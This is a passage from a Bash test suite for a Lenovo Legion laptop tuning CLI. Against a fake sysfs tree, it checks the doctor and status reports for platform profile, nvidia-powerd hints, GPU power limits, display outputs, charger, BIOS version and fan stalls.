    [[ "$json" == *",\"platform\":$PLATFORM_DEFAULT}" ]] || \
        assert_eq "...,\"platform\":$PLATFORM_DEFAULT}" "$json" 'status --json did not end with the exact default platform'
    assert_platform "$json" 'the default platform object is not the documented value' \
        "platform == json.loads('$PLATFORM_DEFAULT')"

    text="$(run_cli status)"
    assert_eq "$(printf '%s\n' 'Platform:        balanced (choices: low-power balanced performance custom)' \
        'BIOS:            SMCN19WW (06/18/2025)' 'Charger:         AC adapter (Mains)' \
        'GPU outputs:     DP-1 disconnected, HDMI-A-1 disconnected' 'Boot service:    enabled / active')" \
        "$(grep -B4 '^Boot service:' <<<"$text")" 'the platform lines are not right before Boot service'
}

case_platform_profile_is_read_from_the_handler_by_name() {
    local gamezone="$PLATFORM_PROFILES/platform-profile-0" legion="$PLATFORM_PROFILES/platform-profile-1" report rc
    mkdir -p "$legion"
    printf 'lenovo-legion\n' > "$legion/name"
    printf 'low-power balanced performance custom\n' > "$legion/choices"
    printf 'performance\n' > "$legion/profile"
    printf 'low-power\n' > "$ACPI_PLATFORM_PROFILE"
    assert_doctor_line OK Platform-profile 'balanced (lenovo-wmi-gamezone; choices: low-power balanced performance custom)' \
        "$(run_cli doctor)" 'gamezone at index 0 lost to another handler or the legacy file'
    mv "$gamezone" "$PLATFORM_PROFILES/swap"
    mv "$legion" "$gamezone"
    mv "$PLATFORM_PROFILES/swap" "$legion"
    assert_doctor_line OK Platform-profile 'balanced (lenovo-wmi-gamezone; choices: low-power balanced performance custom)' \
        "$(run_cli doctor)" 'gamezone at index 1 lost to the handler at index 0'
    assert_platform "$(run_cli status --json)" 'status --json did not take the gamezone profile' \
        'platform["profile"] == "balanced"'

    rm -rf "$legion"
    printf 'Bal@nced\n' > "$gamezone/profile"
    assert_doctor_line OK Platform-profile 'low-power (ACPI platform_profile; choices: low-power balanced performance custom)' \
        "$(run_cli doctor)" 'a junk gamezone profile was not dropped for the legacy file'

    rm -rf "$PLATFORM_PROFILES"
    report="$(run_cli doctor)"
    assert_doctor_line OK Platform-profile \
        "low-power (ACPI platform_profile; choices: low-power balanced performance custom); manual power and fan settings take effect only in custom, so the firmware's own limits for low-power apply" \
        "$report" 'no class root did not fall back to the legacy file'
    assert_contains 'Platform:        low-power (choices: low-power balanced performance custom)' "$(run_cli status)" \
        'status did not show the legacy profile'

    rm -f "$ACPI_PLATFORM_PROFILE" "${ACPI_PLATFORM_PROFILE}_choices"
    rc=0
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" "doctor failed without a platform profile: $report"
    assert_doctor_line OK Platform-profile 'not exposed by this kernel' "$report" 'no platform profile was not "not exposed"'
    assert_platform "$(run_cli status --json)" 'no platform profile was not null with no choices' \
        'platform["profile"] is None and platform["choices"] == []'
    assert_contains 'Platform:        unavailable' "$(run_cli status)" 'status did not say the platform profile is unavailable'

    mkdir -p "$legion"
    printf 'lenovo-legion\n' > "$legion/name"
    printf 'quiet balanced performance\n' > "$legion/choices"
    printf 'quiet\n' > "$legion/profile"
    assert_doctor_line OK Platform-profile 'quiet (lenovo-legion; choices: quiet balanced performance); this kernel offers no custom profile' \
        "$(run_cli doctor)" 'the only handler was not read by its name'
    rm -rf "$legion"

    mkdir -p "$gamezone"
    printf 'lenovo-wmi-gamezone\n' > "$gamezone/name"
    printf 'low-power balanced performance custom\n' > "$gamezone/choices"
    printf 'custom\n' > "$gamezone/profile"
    assert_doctor_line OK Platform-profile \
        'custom (lenovo-wmi-gamezone; choices: low-power balanced performance custom); manual power and fan settings take effect in this profile' \
        "$(run_cli doctor)" 'the custom profile was not reported as the one manual settings take effect in'
    printf 'balanced\n' > "$gamezone/profile"
    printf 'low-power balanced performance\n' > "$gamezone/choices"
    assert_doctor_line OK Platform-profile \
        'balanced (lenovo-wmi-gamezone; choices: low-power balanced performance); this kernel offers no custom profile' \
        "$(run_cli doctor)" 'choices without custom were not reported'
    printf 'low-power Bal@nced BALANCED balanced %s performance custom\n' "$(printf 'x%.0s' {1..33})" > "$gamezone/choices"
    assert_platform "$(run_cli status --json)" 'a junk choice was not dropped' \
        'platform["choices"] == ["low-power", "balanced", "performance", "custom"]'
    printf 'p%d ' {1..20} > "$gamezone/choices"
    assert_platform "$(run_cli status --json)" 'more than 16 choices were kept' \
        'platform["choices"] == ["p%d" % i for i in range(1, 17)]'
}

case_platform_gpu_services_names_the_nvidia_powerd_fix_and_never_runs_it() {
    local report baseline spec powerd enabled want rc
    baseline="$(doctor_warnings_of "$(run_cli doctor)")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    for spec in \
        'inactive|enabled|sudo systemctl enable --now nvidia-powerd' \
        'active|disabled|sudo systemctl enable --now nvidia-powerd' \
        'inactive|masked|sudo systemctl unmask nvidia-powerd && sudo systemctl enable --now nvidia-powerd'; do
        IFS='|' read -r powerd enabled want <<<"$spec"
        local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_POWERD="$powerd" LEGION_FAKE_NVIDIA_POWERD_ENABLED="$enabled")
        : > "$LOG"
        rc=0
        report="$(run_cli doctor)" || rc=$?
        assert_eq '0' "$rc" "nvidia-powerd $powerd ($enabled) failed doctor"
        assert_doctor_line WARN GPU-services \
            "nvidia-powerd $powerd ($enabled), nvidia-persistenced inactive (enabled), persistence mode disabled; nvidia-powerd is $powerd ($enabled), so the GPU may stay below its rated power: $want" \
            "$report" "nvidia-powerd $powerd ($enabled) did not WARN with its fix"
        assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" \
            "nvidia-powerd $powerd ($enabled) was not exactly one warning"
        run_cli status >/dev/null
        run_cli status --json >/dev/null
        assert_eq '' "$(grep -E 'systemctl .*(enable|start|unmask)' "$LOG" || true)" \
            "doctor or status ran a systemctl verb with nvidia-powerd $powerd ($enabled)"
    done

    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_POWERD=not-found)
    : > "$LOG"
    report="$(run_cli doctor)"
    assert_doctor_line WARN GPU-services \
        'nvidia-powerd not installed, nvidia-persistenced inactive (enabled), persistence mode disabled; nvidia-powerd is not installed, so the GPU may stay below its rated power: install the package that ships it (nvidia-utils on Arch), then sudo systemctl enable --now nvidia-powerd' \
        "$report" 'an uninstalled nvidia-powerd did not WARN with the package and the fix'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" \
        'an uninstalled nvidia-powerd was not exactly one warning'
    assert_eq '' "$(grep -E 'systemctl .*(enable|start|unmask)' "$LOG" || true)" \
        'doctor ran a systemctl verb with nvidia-powerd not installed'

    for spec in 'active|static|nvidia-powerd active (static)' \
                'active|enabled-runtime|nvidia-powerd active (enabled-runtime)'; do
        IFS='|' read -r powerd enabled want <<<"$spec"
        local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_POWERD="$powerd" LEGION_FAKE_NVIDIA_POWERD_ENABLED="$enabled")
        report="$(run_cli doctor)"
        assert_doctor_line OK GPU-services "$want, nvidia-persistenced inactive (enabled), persistence mode disabled" \
            "$report" "nvidia-powerd $powerd ($enabled) did not keep the OK text"
        assert_contains "Doctor result: 0 failure(s), $baseline warning(s)." "$report" \
            "nvidia-powerd $powerd ($enabled) added a warning"
    done

    rm -rf "${MODULES:?}/nvidia"
    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_POWERD=inactive)
    assert_doctor_line OK GPU-services 'nvidia-powerd inactive (enabled)' "$(run_cli doctor)" \
        'an unloaded nvidia driver still got the nvidia-powerd fix'
}

case_platform_gpu_power_limit_names_the_profile_below_the_default() {
    local report baseline row spec
    local head='enforced 85 W, requested 175 W, default 95 W, range 5-175 W, drawing 140.5 W; changing it: untested, this check never writes'
    local tail='; enforced is below the default, so something outside this tool caps the GPU: '
    baseline="$(doctor_warnings_of "$(run_cli doctor)")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    local -a LEGION_TEST_ENV=(LEGION_FAKE_GPU_LIMIT_W=85 LEGION_FAKE_GPU_DEFAULT_W=95)
    report="$(run_cli doctor)"
    assert_doctor_line WARN GPU-power-limit \
        "$head${tail}likely the platform profile 'balanced' (Balanced is reported, unverified, to hold the GPU near 85 W on a related Legion)" \
        "$report" 'an enforced limit below the default did not name the balanced platform profile'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" \
        'the below-default hint was not exactly one warning'

    printf 'performance\n' > "$PLATFORM_PROFILES/platform-profile-0/profile"
    assert_doctor_line WARN GPU-power-limit \
        "$head${tail}the platform profile is 'performance', so the cap likely comes from the firmware or nvidia-powerd" \
        "$(run_cli doctor)" 'the performance profile did not get its own tail'
    printf 'custom\n' > "$PLATFORM_PROFILES/platform-profile-0/profile"
    assert_doctor_line WARN GPU-power-limit \
        "$head${tail}the platform profile is 'custom', so the cap likely comes from the firmware or nvidia-powerd" \
        "$(run_cli doctor)" 'the custom profile did not get the firmware-or-powerd tail'
    rm -rf "$PLATFORM_PROFILES"
    rm -f "$ACPI_PLATFORM_PROFILE" "${ACPI_PLATFORM_PROFILE}_choices"
    assert_doctor_line WARN GPU-power-limit "$head${tail}likely the firmware platform profile or nvidia-powerd" \
        "$(run_cli doctor)" 'an unknown platform profile did not get its own tail'

    for spec in 'LEGION_FAKE_GPU_LIMIT_W=95 LEGION_FAKE_GPU_DEFAULT_W=95' \
                'LEGION_FAKE_GPU_LIMIT_W=85 LEGION_FAKE_GPU_DEFAULT_W=95 LEGION_FAKE_GPU_REQUESTED_W=85'; do
        read -r -a LEGION_TEST_ENV <<<"$spec"
        report="$(run_cli doctor)"
        row="$(grep -E '^(OK|WARN) +GPU-power-limit ' <<<"$report")"
        assert_match "$row" 'OK *' "$spec did not keep GPU-power-limit OK (row: $row)"
        refute_contains 'below the default' "$row" "$spec got the below-default hint"
    done

    LEGION_TEST_ENV=()
    run_cli configure gpucap --stapm 50 --slow 55 --fast 60 --temp 80 --gpu-power-limit 150 >/dev/null
    run_cli apply gpucap >/dev/null
    assert_file_contains 'POWER_LIMIT_W=150' "$STATE/gpu-limits.env" 'the GPU power limit was not recorded'
    LEGION_TEST_ENV=(LEGION_FAKE_GPU_LIMIT_W=85 LEGION_FAKE_GPU_DEFAULT_W=95)
    row="$(run_cli doctor | grep -E '^(OK|WARN) +GPU-power-limit ' || true)"
    assert_match "$row" 'OK *' "a limit this tool set was blamed on the platform profile (row: $row)"
    refute_contains 'below the default' "$row" 'a limit this tool set got the below-default hint'
}

case_platform_dgpu_outputs_are_listed_without_waking_the_gpu() {
    local calls="$FAKE_ROOT_DIR/nvidia-calls" report
    local mode='hybrid: the internal panel is driven by the AMD GPU at 0000:06:00.0'
    local amd="AMD card1: DP-2 disconnected, eDP-1 connected; $PLATFORM_OUTPUTS_TAIL"
    printf 'connected\n' > "$DRM/card0-HDMI-A-1/status"
    mkdir -p "$DRM/card0-Writeback-1" "$DRM/card0-Bad_Name"
    printf 'connected\n' > "$DRM/card0-Writeback-1/status"
    printf 'connected\n' > "$DRM/card0-Bad_Name/status"
    printf 'maybe\n' > "$DRM/card0-DP-1/status"
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU-outputs "NVIDIA card0: DP-1 unknown, HDMI-A-1 connected; $amd" "$report" \
        'a connected HDMI was not named under NVIDIA, or a writeback, junk or unknown connector got through'
    assert_doctor_line OK GPU-mode "$mode" "$report" 'a connected HDMI changed the GPU mode'
    assert_contains 'GPU outputs:     DP-1 unknown, HDMI-A-1 connected' "$(run_cli status)" \
        'status did not list the NVIDIA outputs'
    rm -rf "$DRM/card0-Writeback-1" "$DRM/card0-Bad_Name"
    printf 'disconnected\n' > "$DRM/card0-DP-1/status"

    local second="$FAKE_ROOT_DIR/second-nvidia/0000:02:00.0"
    mkdir -p "$second" "$DRM/card2" "$DRM/card2-DP-3"
    printf '0x10de\n' > "$second/vendor"
    ln -sfn "$second" "$DRM/card2/device"
    printf 'disconnected\n' > "$DRM/card2-DP-3/status"
    assert_doctor_line OK GPU-outputs \
        "NVIDIA card0: DP-1 disconnected, HDMI-A-1 connected; AMD card1: DP-2 disconnected, eDP-1 connected; NVIDIA card2: DP-3 disconnected; $PLATFORM_OUTPUTS_TAIL" \
        "$(run_cli doctor)" 'a second NVIDIA card was not named by its vendor'
    rm -rf "$DRM/card2" "$DRM/card2-DP-3" "${FAKE_ROOT_DIR:?}/second-nvidia"

    mkdir -p "$DRM/card0-eDP-1"
    printf 'connected\n' > "$DRM/card0-eDP-1/status"
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU-mode 'discrete (dGPU only): the internal panel is driven by the NVIDIA GPU' "$report" \
        'a second connected eDP later in DRM order took the GPU mode from the first'
    assert_doctor_line OK GPU-outputs "NVIDIA card0: DP-1 disconnected, HDMI-A-1 connected, eDP-1 connected; $amd" \
        "$report" 'two connected eDP panels were not both listed'
    assert_gpu "$(run_cli status --json)" 'the first connected eDP in DRM order did not set gpu.mode' 'gpu["mode"] == "discrete"'
    rm -rf "$DRM/card0-eDP-1"

    printf 'suspended\n' > "$GPU_PCI/power/runtime_status"
    local -a LEGION_TEST_ENV=(LEGION_FAKE_NVIDIA_SMI_CALLS="$calls")
    assert_platform "$(run_cli status --json)" 'an asleep dGPU did not list its outputs' \
        'platform["dgpu_outputs"] == [{"connector": "DP-1", "status": "disconnected"}, {"connector": "HDMI-A-1", "status": "connected"}]'
    run_cli status >/dev/null
    [[ ! -e "$calls" ]] || {
        printf 'FAIL: status ran nvidia-smi on a suspended dGPU to list its outputs:\n%s\n' "$(<"$calls")" >&2
        exit 1
    }
    LEGION_TEST_ENV=()
    printf 'active\n' > "$GPU_PCI/power/runtime_status"

    rm -rf "$DRM"/card0-*
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU-outputs \
        "NVIDIA card0: no display connectors (nvidia-drm without modeset, or none wired to it); $amd" \
        "$report" 'an NVIDIA card without connectors was not named'
    assert_doctor_line OK GPU-mode "$mode" "$report" 'an NVIDIA card without connectors changed the GPU mode'
    assert_platform "$(run_cli status --json)" 'an NVIDIA card without connectors did not give []' \
        'platform["dgpu_outputs"] == []'
    assert_contains 'GPU outputs:     none' "$(run_cli status)" 'status did not say the NVIDIA card has no outputs'

    rm -rf "$DRM/card0"
    report="$(run_cli doctor)"
    assert_doctor_line OK GPU-outputs "NVIDIA: no DRM card; $amd" "$report" 'an NVIDIA GPU without a DRM card was not named'
    assert_doctor_line OK GPU-mode "$mode" "$report" 'a missing NVIDIA DRM card changed the GPU mode'

    rm -rf "$GPU_PCI"
    report="$(run_cli doctor)"
    refute_contains 'GPU-outputs' "$report" 'a machine without an NVIDIA GPU got a GPU-outputs row'
    assert_platform "$(run_cli status --json)" 'no NVIDIA GPU did not give dgpu_outputs null' \
        'platform["dgpu_outputs"] is None'
    refute_contains 'GPU outputs:' "$(run_cli status)" 'status printed GPU outputs without an NVIDIA GPU'
}

case_platform_charger_warns_on_usb_c() {
    local report baseline rc
    baseline="$(doctor_warnings_of "$(run_cli doctor)")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    printf '1\n' > "$USBC_SUPPLY/online"
    rc=0
    report="$(run_cli doctor)" || rc=$?
    assert_eq '0' "$rc" "USB-C power failed doctor: $report"
    assert_doctor_line WARN Charger \
        'USB-C power delivery online, 100 W negotiated; sustained CPU and GPU limits may not hold on USB-C power: use the barrel adapter for sustained load' \
        "$report" 'USB-C power did not WARN with the negotiated watts'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" 'USB-C power was not exactly one warning'
    assert_contains '"charger":{"source":"usb-c","watts":100}' "$(run_cli status --json)" \
        'status --json did not report 100 W of USB-C'
    assert_contains 'Charger:         USB-C, 100 W negotiated' "$(run_cli status)" 'status did not report USB-C'

    printf 'C PD [PD]\n' > "$USBC_SUPPLY/usb_type"
    printf '15000000\n' > "$USBC_SUPPLY/voltage_now"
    printf '4366000\n' > "$USBC_SUPPLY/current_now"
    assert_platform "$(run_cli status --json)" 'a [PD] contract of 65.5 W was not read' \
        'platform["charger"] == {"source": "usb-c", "watts": 65.5}'

    printf '[C] PD\n' > "$USBC_SUPPLY/usb_type"
    assert_platform "$(run_cli status --json)" 'a USB-C supply outside PD mode reported watts' \
        'platform["charger"] == {"source": "usb-c", "watts": None}'
    assert_doctor_line WARN Charger 'USB-C power delivery online, watts not reported; sustained' "$(run_cli doctor)" \
        'USB-C without watts did not WARN'
    assert_contains 'Charger:         USB-C, watts not reported' "$(run_cli status)" 'status did not say the watts are not reported'

    printf 'C [PD] PD_PPS\n' > "$USBC_SUPPLY/usb_type"
    printf 'junk\n' > "$USBC_SUPPLY/voltage_now"
    assert_platform "$(run_cli status --json)" 'a junk voltage_now gave watts' \
        'platform["charger"] == {"source": "usb-c", "watts": None}'

    printf '2\n' > "$USBC_SUPPLY/online"
    assert_platform "$(run_cli status --json)" 'a USB-C supply with online 2 was not usb-c' \
        'platform["charger"]["source"] == "usb-c"'

    printf '0\n' > "$USBC_SUPPLY/online"
    set_ac_online 0
    assert_doctor_line OK Charger 'on battery: no AC adapter or USB-C supply online' "$(run_cli doctor || true)" \
        'an offline adapter was not reported as battery'
    assert_platform "$(run_cli status --json)" 'an offline adapter was not battery' \
        'platform["charger"] == {"source": "battery", "watts": None}'
    assert_contains 'Charger:         on battery' "$(run_cli status)" 'status did not say on battery'

    mkdir -p "$POWER_SUPPLY/hidpp_battery_0"
    printf 'USB\n' > "$POWER_SUPPLY/hidpp_battery_0/type"
    printf 'Device\n' > "$POWER_SUPPLY/hidpp_battery_0/scope"
    printf '1\n' > "$POWER_SUPPLY/hidpp_battery_0/online"
    rm -rf "${POWER_SUPPLY:?}/ADP0" "$USBC_SUPPLY"
    assert_doctor_line OK Charger "unknown: no Mains or USB-C supply under $POWER_SUPPLY" "$(run_cli doctor || true)" \
        'no Mains and no USB-C supply was not unknown, or a device-scoped USB supply counted'
    assert_platform "$(run_cli status --json)" 'no supply was not unknown' \
        'platform["charger"] == {"source": "unknown", "watts": None}'
    assert_contains 'Charger:         unknown' "$(run_cli status)" 'status did not say the charger is unknown'
}

case_platform_bios_is_recorded_at_apply_and_compared_in_doctor() {
    local report baseline before lib_before out
    local warned='SMCN20WW (06/18/2025) differs from SMCN19WW (06/18/2025) recorded by the last apply: BIOS updates are reported to have changed thermal limits on a related Legion model, so re-apply, re-check Limits and the GPU rows, and re-measure (docs/TUNING.md)'
    lib_before="$(platform_digest "$LIB")"
    report="$(run_cli doctor)"
    baseline="$(doctor_warnings_of "$report")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    refute_contains 'BIOS_' "$(<"$STATE/last-apply.env")" 'the fixture record already holds the BIOS keys'
    assert_doctor_line OK BIOS 'SMCN19WW (06/18/2025); no apply in this boot has recorded it' "$report" \
        'a record from an older version without the BIOS keys did not read as unrecorded'
    # The first apply of a boot captures the firmware baseline under the state library,
    # as before, so the record goes back before the apply this case measures.
    mv "$STATE/last-apply.env" "$FAKE_ROOT_DIR/last-apply.saved"
    assert_doctor_line OK BIOS 'SMCN19WW (06/18/2025); no apply in this boot has recorded it' "$(run_cli doctor || true)" \
        'no record did not read as unrecorded'
    mv "$FAKE_ROOT_DIR/last-apply.saved" "$STATE/last-apply.env"

    out="$(run_cli apply balanced-plus 2>&1)"
    refute_contains 'BIOS' "$out" 'apply printed a BIOS line'
    assert_eq "$(printf '%s\n' TRIGGER=manual BIOS_VERSION=SMCN19WW BIOS_DATE=06/18/2025)" \
        "$(grep -A2 '^TRIGGER=' "$STATE/last-apply.env")" 'the apply did not record the BIOS right after TRIGGER'
    report="$(run_cli doctor)"
    assert_doctor_line OK BIOS 'SMCN19WW (06/18/2025), as recorded by the last apply; a flash across a reboot is not tracked' \
        "$report" 'the recorded BIOS was not OK'
    assert_contains "Doctor result: 0 failure(s), $baseline warning(s)." "$report" 'a matching BIOS added a warning'
    python3 -c '
import json, sys
last = json.loads(sys.argv[1])["last_apply"]
assert last["bios_version"] == "SMCN19WW" and last["bios_date"] == "06/18/2025", last
' "$(run_cli status --json)" || assert_eq 'bios_version and bios_date' 'something else' 'last_apply lost the BIOS keys'

    printf 'SMCN20WW\n' > "$DMI/bios_version"
    report="$(run_cli doctor)"
    assert_doctor_line WARN BIOS "$warned" "$report" 'a BIOS that differs from the record did not WARN'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" 'a changed BIOS was not exactly one warning'
    before="$(md5sum < "$STATE/last-apply.env")"
    run_cli apply balanced-plus --dry-run >/dev/null 2>&1
    assert_eq "$before" "$(md5sum < "$STATE/last-apply.env")" 'apply --dry-run changed last-apply.env'
    assert_doctor_line WARN BIOS 'differs from SMCN19WW' "$(run_cli doctor)" 'a dry run cleared the BIOS warning'
    run_cli apply balanced-plus >/dev/null 2>&1
    assert_doctor_line OK BIOS 'SMCN20WW (06/18/2025), as recorded by the last apply' "$(run_cli doctor)" \
        'the next apply did not clear the BIOS warning'

    printf '07/01/2025\n' > "$DMI/bios_date"
    assert_doctor_line WARN BIOS 'SMCN20WW (07/01/2025) differs from SMCN20WW (06/18/2025)' "$(run_cli doctor)" \
        'a changed BIOS date did not WARN'

    printf 'SMCN\001\tX%s\n' "$(printf 'y%.0s' {1..80})" > "$DMI/bios_version"
    assert_platform "$(run_cli status --json)" 'a hostile DMI BIOS version was not cleaned and capped' \
        'platform["bios_version"] == ("SMCNX" + "y" * 80)[:64]'
    printf '%s B\n' "$(printf 'A%.0s' {1..63})" > "$DMI/bios_version"
    run_cli apply balanced-plus >/dev/null 2>&1
    assert_doctor_line OK BIOS "$(printf 'A%.0s' {1..63}) (07/01/2025), as recorded by the last apply" "$(run_cli doctor)" \
        'a BIOS version cut at a space did not match its own record after an apply'

    rm -f "$DMI/bios_version" "$DMI/bios_date"
    assert_doctor_line OK BIOS 'not reported by DMI' "$(run_cli doctor)" 'a missing DMI BIOS was not "not reported"'
    assert_platform "$(run_cli status --json)" 'a missing DMI BIOS was not null' \
        'platform["bios_version"] is None and platform["bios_date"] is None'
    assert_contains 'BIOS:            unknown' "$(run_cli status)" 'status did not say the BIOS is unknown'
    run_cli apply balanced-plus >/dev/null 2>&1
    assert_eq "$(printf '%s\n' BIOS_VERSION= BIOS_DATE=)" "$(grep '^BIOS_' "$STATE/last-apply.env")" \
        'an apply without a DMI BIOS did not record empty values'

    assert_eq "$lib_before" "$(platform_digest "$LIB")" 'an apply, doctor or status wrote under the state library'
}

case_platform_fans_warn_on_a_stalled_fan() {
    local fans="$HWMON/hwmon1" report baseline
    baseline="$(doctor_warnings_of "$(run_cli doctor)")"
    [[ -n "$baseline" ]] || assert_eq 'a passing doctor' 'none' 'the default doctor did not pass'
    printf '0\n' > "$fans/fan2_input"
    report="$(run_cli doctor)"
    assert_doctor_line WARN Fans \
        'legion_hwmon: fan1 3000 rpm, fan2 0 rpm; fan2 reads 0 rpm while fan1 spins at 3000 rpm: check that fan under load' \
        "$report" 'a stalled fan beside a spinning one did not WARN naming it'
    assert_contains "Doctor result: 0 failure(s), $(( baseline + 1 )) warning(s)." "$report" 'a stalled fan was not exactly one warning'

    printf '3000\n' > "$fans/fan2_input"
    printf '0\n' > "$fans/fan4_input"
    report="$(run_cli doctor)"
    assert_doctor_line OK Fans 'legion_hwmon: fan1 3000 rpm, fan2 3000 rpm, fan4 0 rpm' "$report" \
        'an idle fan4 beside spinning fan1 and fan2 was a warning'
    assert_contains "Doctor result: 0 failure(s), $baseline warning(s)." "$report" 'an idle fan4 added a warning'
    printf '0\n' > "$fans/fan1_input"
    assert_doctor_line WARN Fans \
        'legion_hwmon: fan1 0 rpm, fan2 3000 rpm, fan4 0 rpm; fan1 reads 0 rpm while fan2 spins at 3000 rpm: check that fan under load' \
        "$(run_cli doctor)" 'a stalled fan1 beside a spinning fan2 did not WARN naming fan1'
    printf '0\n' > "$fans/fan2_input"
    printf '3000\n' > "$fans/fan4_input"
    assert_doctor_line OK Fans 'legion_hwmon: fan1 0 rpm, fan2 0 rpm, fan4 3000 rpm' "$(run_cli doctor)" \
        'a spinning fan4 beside idle fan1 and fan2 was a warning'
    rm -f "$fans/fan4_input"

    assert_doctor_line OK Fans 'legion_hwmon: fan1 0 rpm, fan2 0 rpm' "$(run_cli doctor)" 'two idle fans were a warning'
    printf '900\n' > "$fans/fan1_input"
    assert_doctor_line OK Fans 'legion_hwmon: fan1 900 rpm, fan2 0 rpm' "$(run_cli doctor)" \
        'a fan at 0 beside one at 900 rpm was a warning'
    printf 'abc\n' > "$fans/fan2_input"
    assert_doctor_line OK Fans 'legion_hwmon: fan1 900 rpm, fan2 unreadable' "$(run_cli doctor)" \
        'a junk fan value was not unreadable'

    printf '3000\n' > "$fans/fan1_input"
    printf '0\n' > "$HWMON/hwmon0/fan1_input"
    assert_doctor_line OK Fans 'k10temp: fan1 0 rpm; legion_hwmon: fan1 3000 rpm, fan2 unreadable' "$(run_cli doctor)" \
        'fans on two sensor chips were compared with each other'
    printf '0\n' > "$fans/fan2_input"
    assert_doctor_line WARN Fans \
        'k10temp: fan1 0 rpm; legion_hwmon: fan1 3000 rpm, fan2 0 rpm; legion_hwmon fan2 reads 0 rpm while fan1 spins at 3000 rpm: check that fan under load' \
        "$(run_cli doctor)" 'a stall beside a second sensor chip did not name its chip'
    mkdir -p "$HWMON/hwmon2"
    printf 'legion_hwmon\n' > "$HWMON/hwmon2/name"
    printf '2500\n' > "$HWMON/hwmon2/fan1_input"
    printf '3000\n' > "$HWMON/hwmon2/fan2_input"
    assert_doctor_line WARN Fans \
        'k10temp: fan1 0 rpm; legion_hwmon (hwmon1): fan1 3000 rpm, fan2 0 rpm; legion_hwmon (hwmon2): fan1 2500 rpm, fan2 3000 rpm; legion_hwmon (hwmon1) fan2 reads 0 rpm while fan1 spins at 3000 rpm: check that fan under load' \
        "$(run_cli doctor)" 'two chips with one name did not tell the stalled one apart'
    rm -rf "${HWMON:?}/hwmon2"

    rm -f "$HWMON"/*/fan*_input
    assert_doctor_line OK Fans \
        "no fan speed sensors under $HWMON (lenovo-wmi-other provides them from kernel 7.0, LenovoLegionLinux earlier)" \
        "$(run_cli doctor)" 'no fan inputs did not say so'
}

case_platform_doctor_and_status_write_nothing() {
    local before command
    local -a argv
    printf '1\n' > "$USBC_SUPPLY/online"
    printf '0\n' > "$HWMON/hwmon1/fan2_input"
    mkdir -p "$LIB"
    printf 'STAPM_W=70.000\nSLOW_W=75.000\nFAST_W=85.000\nTEMP_C=72.000\n' > "$LIB/stock-limits.env"
    before="$(platform_digest "$FAKE_ROOT/sys" "$LIB")"
    : > "$LOG"
    for command in doctor status "status --json"; do
        read -r -a argv <<<"$command"
        run_cli "${argv[@]}" >/dev/null 2>&1 || true
    done
    assert_eq "$before" "$(platform_digest "$FAKE_ROOT/sys" "$LIB")" 'doctor or status wrote under sys or the state library'
    assert_eq '' "$(grep '^systemctl' "$LOG" || true)" 'doctor or status ran a systemctl verb beyond is-enabled and is-active'
}

run_case case_platform_rows_and_json_in_the_default_root \
    'the default root prints every platform row OK with the documented text and the exact platform JSON'
run_case case_platform_profile_is_read_from_the_handler_by_name \
    'the platform profile comes from the gamezone handler by name, else the legacy file, and junk is dropped'
run_case case_platform_gpu_services_names_the_nvidia_powerd_fix_and_never_runs_it \
    'an inactive, disabled, masked or uninstalled nvidia-powerd WARNs with the fix, and nothing enables or starts it'
run_case case_platform_gpu_power_limit_names_the_profile_below_the_default \
    'an enforced GPU limit below the default WARNs naming the platform profile, unless a request or record explains it'
run_case case_platform_dgpu_outputs_are_listed_without_waking_the_gpu \
    'the dGPU outputs are listed per card without waking the GPU, and GPU-mode is unchanged'
run_case case_platform_charger_warns_on_usb_c \
    'the charger row WARNs on USB-C with the negotiated watts and is OK on mains, battery or unknown'
run_case case_platform_bios_is_recorded_at_apply_and_compared_in_doctor \
    'apply records the BIOS in last-apply.env, doctor WARNs when DMI differs, and nothing is written under the state library'
run_case case_platform_fans_warn_on_a_stalled_fan \
    'the fans row WARNs only when fan1 or fan2 reads 0 rpm beside the other above 1000 rpm on the same chip'
run_case case_platform_doctor_and_status_write_nothing \
    'doctor and status write nothing under sys or the state library and run no systemctl verb'

# Battery charge mode (BATTERY_CONSERVATION). A plain file cannot imitate the kernel's
# charge_types read format, so a check of state after a write first rewrites the fake in
# that format; the write itself is checked by the file's content.
charge_mode_digest() {
    local dir
    for dir in "$POWER_SUPPLY" "$PLATFORM_BUS" "$FAKE_ROOT/sys/devices/platform" "$ETC"; do
        [[ -e "$dir" ]] || { printf '%s absent\n' "$dir"; continue; }
        find "$dir" -printf '%p %y %m %s %T@\n' | sort
        find "$dir" -type f -readable -print0 | sort -z | xargs -0 -r md5sum
    done
}

charge_mode_battery_of() {
    python3 -c 'import json, sys; print(json.dumps(json.loads(sys.argv[1])["battery"], separators=(",", ":")))' "$1"
}

charge_mode_row_of() {
    grep -E '^(OK|WARN|FAIL) +Charge-mode ' <<<"$1" || true
}

# assert_charge_mode_views BATTERY_STATUS STATUS_LINE JSON DOCTOR_ROW MESSAGE: battery status
# exactly, the status line, the battery JSON object exactly and the doctor row exactly.
assert_charge_mode_views() {
    local battery_status="$1" status_line="$2" json="$3" row="$4" message="$5"
    assert_eq "$battery_status" "$(run_cli battery status)" "$message: battery status"
    assert_eq "$battery_status" "$(run_cli battery)" "$message: battery without status"
    assert_eq "Battery charge:  $status_line" "$(run_cli status | grep '^Battery charge:')" "$message: status"
    assert_eq "$json" "$(charge_mode_battery_of "$(run_cli status --json)")" "$message: status --json"
    assert_eq "$row" "$(charge_mode_row_of "$(run_cli doctor)")" "$message: doctor"
}

